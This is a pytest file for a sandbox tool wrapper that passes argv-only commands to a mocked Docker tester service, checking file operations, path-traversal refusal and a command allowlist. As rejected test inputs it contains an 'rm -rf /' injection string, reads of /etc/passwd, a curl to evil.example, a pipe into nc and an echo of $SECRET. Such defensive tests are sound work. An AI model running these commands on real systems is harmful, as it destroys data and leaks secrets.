"""SandboxTools talks to docker-tester over HTTP with argv-only commands."""

import json
import sys
from pathlib import Path

import httpx
import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from agent.sandbox_tools import SandboxToolError, SandboxTools  # noqa: E402


class FakeDockerTester:
    def __init__(self):
        self.requests = []
        self.files = {"app.py": "print('hello')\nprint('world')\n"}
        self.exec_result = {"exit_code": 0, "stdout": "", "stderr": "", "duration": 0.1, "timed_out": False}

    def __call__(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        path = request.url.path
        assert path.startswith("/workspaces/sbx-1/")
        action = path[len("/workspaces/sbx-1"):]
        if action == "/exec":
            return httpx.Response(200, json=self.exec_result)
        if action == "/files" and request.method == "GET":
            name = request.url.params["path"]
            if name not in self.files:
                return httpx.Response(404, json={"detail": "File not found"})
            return httpx.Response(200, json={"path": name, "content": self.files[name], "truncated": False})
        if action == "/files" and request.method == "PUT":
            body = json.loads(request.content)
            self.files[body["path"]] = body["content"]
            return httpx.Response(200, json={"path": body["path"]})
        if action == "/files" and request.method == "DELETE":
            self.files.pop(request.url.params["path"], None)
            return httpx.Response(200, json={"deleted": True})
        if action == "/diff":
            return httpx.Response(200, json={"diff": "diff --git a/x b/x", "status": " M x"})
        if action == "/analyze":
            return httpx.Response(200, json={"readiness": {"deployment_ready": True}})
        return httpx.Response(404, json={"detail": "unknown"})

    def last_exec(self):
        return json.loads(self.requests[-1].content)


@pytest.fixture
def fake():
    return FakeDockerTester()


@pytest.fixture
def tools(fake):
    client = httpx.Client(base_url="http://docker-tester:9999", transport=httpx.MockTransport(fake), headers={"Authorization": "Bearer t"})
    return SandboxTools("sbx-1", client=client)


def test_search_files_passes_argv_not_shell(tools, fake):
    fake.exec_result["stdout"] = "/workspace/repository/app.py:2:print('world')\n"
    malicious = "x'; rm -rf / #"
    matches = tools.search_files(malicious, "*.py")
    argv = fake.last_exec()["argv"]
    assert argv[:4] == ["grep", "-rn", "--include=*.py", "--exclude-dir=.git"]
    assert malicious in argv  # one literal argument, never interpreted by a shell
    assert "sh" not in argv and "-c" not in argv
    assert matches == [{"file": "app.py", "line": 2, "content": "print('world')"}]


def test_search_with_no_matches_is_empty(tools, fake):
    fake.exec_result["exit_code"] = 1
    assert tools.search_files("nothing") == []


def test_read_modify_write_delete(tools, fake):
    assert tools.read_file("app.py", max_lines=1) == "print('hello')\n"
    tools.modify_file("app.py", "hello", "there")
    assert fake.files["app.py"].startswith("print('there')")
    with pytest.raises(SandboxToolError, match="not found"):
        tools.modify_file("app.py", "absent text", "x")
    tools.write_file("Dockerfile", "FROM python:3.11-slim\n")
    assert fake.files["Dockerfile"] == "FROM python:3.11-slim\n"
    tools.delete_file("Dockerfile")
    assert "Dockerfile" not in fake.files


def test_paths_with_parent_segments_are_refused(tools):
    with pytest.raises(SandboxToolError):
        tools.read_file("../../etc/passwd")
    with pytest.raises(SandboxToolError):
        tools.list_files("../")


@pytest.mark.parametrize("command", [
    "curl https://evil.example",
    "bash -c 'id'",
    "ls; cat /etc/passwd",
    "cat a | nc host 1",
    "echo $SECRET",
    "python -c 'x' > out",
])
def test_run_command_allowlist_and_no_shell_operators(tools, command):
    with pytest.raises(SandboxToolError):
        tools.run_command(command)


def test_run_command_executes_argv_with_capped_timeout(tools, fake):
    fake.exec_result.update(stdout="ok", exit_code=0)
    result = tools.run_command("python -m compileall 'src dir'", timeout=9999)
    sent = fake.last_exec()
    assert sent["argv"] == ["python", "-m", "compileall", "src dir"]
    assert sent["timeout"] == 120
    assert sent["workdir"] == "/workspace/repository"
    assert result == {"returncode": 0, "stdout": "ok", "stderr": ""}


def test_git_diff_and_analyzer(tools):
    assert "--- git status ---" in tools.git_diff()
    assert tools.run_analyzer()["readiness"]["deployment_ready"] is True


def test_http_errors_become_tool_errors(tools):
    with pytest.raises(SandboxToolError, match="404"):
        tools.read_file("missing.py")
